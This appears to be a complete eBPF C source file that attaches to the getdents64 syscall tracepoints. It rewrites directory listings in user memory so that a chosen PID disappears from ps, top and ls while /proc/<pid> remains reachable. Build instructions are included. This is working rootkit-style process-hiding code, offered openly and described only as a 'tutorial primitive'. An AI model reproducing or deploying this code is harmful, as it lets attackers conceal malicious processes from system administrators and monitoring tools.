// SPDX-License-Identifier: GPL-2.0
//
// Hide a process directory entry from getdents64 by folding its d_reclen into
// the previous entry, so ps/top/ls skip it while /proc/<pid> stays reachable.
//
// Build: clang -O2 -g -target bpf -D__TARGET_ARCH_x86 -c getdents64.bpf.c -o getdents64.bpf.o
#include <linux/bpf.h>
#include <linux/types.h>
#include <bpf/bpf_helpers.h>

#define MAX_NAME 16
#define MAX_ENTRIES 512
#define D_NAME_OFF 19

struct sys_enter_ctx {
    __u64 common;
    __u64 id;
    __u64 args[6];
};

struct sys_exit_ctx {
    __u64 common;
    __s64 id;
    __s64 ret;
};

struct dirent_args {
    __u64 buf;
    __u32 count;
};

struct hidden_name {
    char name[MAX_NAME];
};

struct linux_dirent64_hdr {
    __u64 d_ino;
    __s64 d_off;
    __u16 d_reclen;
    __u8 d_type;
};

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, __u32);
    __type(value, struct dirent_args);
} active_args SEC(".maps");

/* key 0 holds the decimal PID string to hide, e.g. "1234" */
struct {
    __uint(type, BPF_MAP_TYPE_ARRAY);
    __uint(max_entries, 1);
    __type(key, __u32);
    __type(value, struct hidden_name);
} hidden_name SEC(".maps");

static __always_inline int name_matches(struct hidden_name *h, const char *name)
{
    for (int i = 0; i < MAX_NAME; i++) {
        char want = h->name[i];
        char got = name[i];
        if (want == 0)
            return got == 0;
        if (want != got)
            return 0;
    }
    return 0;
}

SEC("tp/syscalls/sys_enter_getdents64")
int handle_getdents_enter(struct sys_enter_ctx *ctx)
{
    __u32 pid = (__u32)(bpf_get_current_pid_tgid() >> 32);
    struct dirent_args a = {};
    a.buf = ctx->args[1];
    a.count = (__u32)ctx->args[2];
    bpf_map_update_elem(&active_args, &pid, &a, BPF_ANY);
    return 0;
}

SEC("tp/syscalls/sys_exit_getdents64")
int handle_getdents_exit(struct sys_exit_ctx *ctx)
{
    __u32 pid = (__u32)(bpf_get_current_pid_tgid() >> 32);
    struct dirent_args *a = bpf_map_lookup_elem(&active_args, &pid);
    if (!a)
        return 0;
    __u64 buf = a->buf;
    __s64 ret = ctx->ret;
    bpf_map_delete_elem(&active_args, &pid);
    if (ret <= 0)
        return 0;

    __u32 zero = 0;
    struct hidden_name *h = bpf_map_lookup_elem(&hidden_name, &zero);
    if (!h || h->name[0] == 0)
        return 0;

    __u64 prev_off = 0;
    __u16 prev_reclen = 0;
    int have_prev = 0;
    __u64 off = 0;

    for (int i = 0; i < MAX_ENTRIES; i++) {
        if (off + sizeof(struct linux_dirent64_hdr) > (__u64)ret)
            break;
        struct linux_dirent64_hdr hdr = {};
        if (bpf_probe_read_user(&hdr, sizeof(hdr), (void *)(buf + off)) < 0)
            break;
        if (hdr.d_reclen < D_NAME_OFF + 1)
            break;
        if (off + hdr.d_reclen > (__u64)ret)
            break;

        char name[MAX_NAME] = {};
        bpf_probe_read_user(name, sizeof(name), (void *)(buf + off + D_NAME_OFF));

        if (name_matches(h, name)) {
            /* Fold this entry into the previous one (tutorial primitive). */
            if (have_prev) {
                __u16 merged = prev_reclen + hdr.d_reclen;
                bpf_probe_write_user((void *)(buf + prev_off + 16), &merged, sizeof(merged));
                prev_reclen = merged;
            }
            /* If this is the first entry there is no previous entry to grow;
             * the entry stays visible. */
        } else {
            prev_off = off;
            prev_reclen = hdr.d_reclen;
            have_prev = 1;
        }
        off += hdr.d_reclen;
    }
    return 0;
}

char LICENSE[] SEC("license") = "GPL";
